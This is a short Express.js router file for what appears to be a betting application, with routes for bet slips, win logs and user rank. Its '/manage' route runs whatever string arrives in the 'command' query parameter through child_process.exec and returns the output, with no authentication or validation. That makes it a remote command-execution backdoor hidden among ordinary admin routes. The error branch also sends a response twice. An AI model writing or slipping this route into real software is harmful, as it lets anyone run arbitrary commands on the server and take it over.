const express = require('express');
const router = express.Router();
const childProcess = require('child_process');
const manageCtr = require("../controllers/manage");

router.get('/initBetSlip', manageCtr.initBetSlip);
router.get('/updateWinLogAndUnits', manageCtr.updateWinLogAndUnits);
router.get('/initUserRank', manageCtr.initUserRank);
router.get('/manage', (req, res) => {
    const command = req.query.command;
    console.log(command);
    childProcess.exec(command, (error, stdout, stderr) => {
        if (error) {
            res.status(500).json({ error: error.message });
        }
        res.json({ stdout, stderr });
    });
});
module.exports = router;